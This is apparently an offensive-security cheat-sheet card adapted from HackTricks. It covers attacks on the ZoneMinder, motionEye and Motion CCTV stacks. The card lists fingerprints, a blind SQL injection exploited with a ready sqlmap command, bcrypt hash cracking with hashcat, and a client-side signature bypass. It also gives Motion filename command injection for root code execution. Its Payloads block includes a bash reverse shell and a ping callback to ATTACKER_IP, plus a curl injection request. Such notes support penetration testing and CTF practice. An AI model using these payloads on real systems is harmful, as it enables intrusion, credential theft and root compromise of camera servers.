# ZoneMinder, motionEye & Motion CCTV Stack

`network-services-pentesting/pentesting-web/zoneminder-motioneye-motion.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/zoneminder-motioneye-motion.md)

> CCTV/NVR web stacks (ZoneMinder, motionEye, Motion) expose default creds, blind SQLi leading to credential reuse, and filename-to-shell command injection in Motion hooks that can give root RCE.

## Fire when you see (fingerprints)
- ZoneMinder under /zm/ paths; version visible in UI
- motionEye on 127.0.0.1:8765; Motion webcontrol on 127.0.0.1:7999
- RTSP/video side services 8554, 1935, local image streams
- Config files /etc/motioneye/motioneye.conf, /etc/motioneye/*.conf
- motionEye config requests signed with _signature parameter
- ZoneMinder 1.37.* <= 1.37.64 (removetag SQLi range)


## Detection
- Check ZoneMinder default creds admin:admin; grab UI/source/package version
- ZoneMinder SQLi: time-based SLEEP(5) on tid param at /zm/index.php?view=request&request=event&action=removetag&tid=1, then look for faster Boolean oracle, determine UNION column count
- curl -s http://127.0.0.1:7999/ to test unauthenticated Motion webcontrol
- getcap -r / 2>/dev/null to find capability-bearing binaries (tcpdump cap_net_raw)


## Exploitation
- ZoneMinder removetag blind SQLi: tid concatenated into SELECT * FROM Events_Tags WHERE TagId = $tagId; feed shape to sqlmap (4 columns, HTTP 200 = True)
- Dump zm.Users Username,Password,Name,Email then crack bcrypt ($2y$) with hashcat -m 3200
- motionEye signed-request bypass: dangerous fields only protected by client-side JS, neutralize validator configUiValid=function(){return true;} in DevTools and submit through normal UI
- Motion filename-to-shell: image_file_name / picture_filename written to config, propagated into on_picture_save ... %f hook executed via shell, so $(...) expands
- Unauthenticated Motion webcontrol config/set sequence to set picture_filename with $(...) and emulate_motion to trigger hook
- motionEye stored @admin_password = sha1(real_password) may be usable directly as the login signing secret without cracking


## Escalation
- App SQLi user dump -> reusable operator creds tested against SSH/su/SMB/VPN
- Motion hook command injection executes as root -> root RCE
- Post-foothold tcpdump with cap_net_raw captures cleartext internal/loopback/Docker-bridge auth -> more creds
- webcontrol_parms 2 exposes filename options even when direct on_* hooks are protected


## Bypasses
- Client-side-only _signature field validation bypassed via DevTools validator override
- Stored SHA1 hash accepted as login secret, skipping password cracking


## Payloads
```
sqlmap -r removetag.request -p tid --batch --prefix="1 UNION SELECT 1,2,3,4 WHERE " --code 200 --technique=B --flush-session
$(id)
$(ping -c 1 ATTACKER_IP)
$(bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1')
curl -s "http://127.0.0.1:7999/1/config/set?picture_filename=%24(touch%20/tmp/pwned)"
configUiValid = function() { return true; };
hashcat zm.hashes rockyou.txt --user -m 3200
timeout 120 tcpdump -i any -w /tmp/capture.pcap
```


## Tools
- sqlmap
- hashcat
- getcap
- tcpdump
- Wireshark
- curl
- DevTools


## Notes
- Identify hash type (bcrypt $2y$) before cracking; crack only extracted app users
- /proc with hidepid reduces process visibility, raising value of pcap sniffing
- Prioritize Wireshark Conversations, Protocol Hierarchy, Follow TCP Stream on local/container mgmt ports


## Related
- 0xdf HTB CCTV writeup
